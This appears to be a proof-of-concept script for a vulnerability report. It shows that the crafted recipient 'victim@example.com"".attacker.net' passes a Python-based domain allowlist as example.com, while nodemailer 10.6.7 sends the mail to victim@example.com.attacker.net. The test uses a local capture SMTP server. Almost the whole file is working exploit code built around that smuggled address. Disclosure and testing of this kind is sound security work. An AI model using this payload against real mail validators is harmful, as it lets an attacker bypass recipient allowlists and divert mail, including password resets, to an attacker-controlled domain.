import net from "node:net";
import { spawnSync } from "node:child_process";
import { existsSync, readFileSync } from "node:fs";
import { createRequire } from "node:module";
import { join } from "node:path";

const nodeModulesDir = process.env.NODEMAILER_NODE_MODULES;
if (!nodeModulesDir || !existsSync(join(nodeModulesDir, "nodemailer/package.json"))) {
  console.error("Set NODEMAILER_NODE_MODULES to a node_modules containing nodemailer@10.6.7");
  process.exit(1);
}
const installedVersion = JSON.parse(
  readFileSync(join(nodeModulesDir, "nodemailer/package.json"), "utf8"),
).version;
if (installedVersion !== "10.6.7") {
  console.error(`Expected nodemailer@10.6.7, found ${installedVersion}`);
  process.exit(1);
}
const require = createRequire(join(nodeModulesDir, "nodemailer/package.json"));
const nodemailer = require("nodemailer");

const host = "172.31.2.11";
const port = 39632;
const recipient = 'victim@example.com"".attacker.net';

const parseWithPython = (raw) => {
  const script = `import sys, json
from email import message_from_string
from email.policy import default
raw = sys.argv[1]
msg = message_from_string("To: " + raw + "\\r\\n\\r\\n", policy=default)
address = msg["To"].addresses[0] if msg["To"].addresses else None
print(json.dumps({
    "username": address.username if address else None,
    "domain": address.domain if address else None,
    "defects": [type(defect).__name__ + ": " + str(defect) for defect in msg["To"].defects],
}))
`;
  const result = spawnSync("python3", ["-c", script, raw], { encoding: "utf8" });
  if (result.status !== 0) throw new Error(result.stderr);
  return JSON.parse(result.stdout);
};

const captured = { mailFrom: null, rcpt: [], data: "" };
const server = net.createServer((socket) => {
  let buffer = "";
  let inData = false;
  socket.write("220 capture.local ESMTP\r\n");
  socket.on("data", (chunk) => {
    buffer += chunk.toString("utf8");
    if (inData) {
      const end = buffer.indexOf("\r\n.\r\n");
      if (end === -1) return;
      captured.data += buffer.slice(0, end);
      buffer = buffer.slice(end + 5);
      inData = false;
      socket.write("250 2.0.0 queued\r\n");
    }
    for (;;) {
      const index = buffer.indexOf("\r\n");
      if (index === -1) break;
      const line = buffer.slice(0, index);
      buffer = buffer.slice(index + 2);
      if (/^(EHLO|HELO)\b/i.test(line)) socket.write("250-localhost\r\n250 OK\r\n");
      else if (/^MAIL FROM:/i.test(line)) {
        captured.mailFrom = line;
        socket.write("250 OK\r\n");
      } else if (/^RCPT TO:/i.test(line)) {
        captured.rcpt.push(line);
        socket.write("250 OK\r\n");
      } else if (/^DATA\b/i.test(line)) {
        inData = true;
        socket.write("354 End data with <CR><LF>.<CR><LF>\r\n");
        break;
      } else if (/^QUIT\b/i.test(line)) {
        socket.write("221 Bye\r\n");
        socket.end();
      } else {
        socket.write("250 OK\r\n");
      }
    }
  });
});
await new Promise((resolveListen, rejectListen) => {
  server.once("error", rejectListen);
  server.listen(port, host, resolveListen);
});

console.log(`nodemailer version: ${installedVersion}`);
const parsed = parseWithPython(recipient);
const allowed = parsed.domain === "example.com";
console.log(`raw recipient: ${JSON.stringify(recipient)}`);
console.log(`validator: ${JSON.stringify(parsed)}`);
console.log(`allowlist_decision: ${allowed ? "ALLOWED" : "REJECTED"}`);
if (!allowed) throw new Error("expected validator to allow example.com");

const transport = nodemailer.createTransport({
  host,
  port,
  secure: false,
  ignoreTLS: true,
  tls: { rejectUnauthorized: false },
});
try {
  const info = await transport.sendMail({
    from: "security@example.com",
    to: recipient,
    subject: "Proof",
    text: "capture",
  });
  console.log(`listener: ${host}:${port}`);
  console.log(`envelope_to: ${JSON.stringify(info.envelope.to)}`);
  console.log(`smtp_mail_from: ${captured.mailFrom}`);
  console.log(`smtp_rcpt_to: ${JSON.stringify(captured.rcpt)}`);
  if (info.envelope.to[0] !== "victim@example.com.attacker.net") {
    throw new Error("expected glued attacker domain");
  }
} finally {
  transport.close();
  await new Promise((resolveClose) => server.close(resolveClose));
}

console.log(
  "RESULT: validator allowed example.com while SMTP delivered to victim@example.com.attacker.net",
);
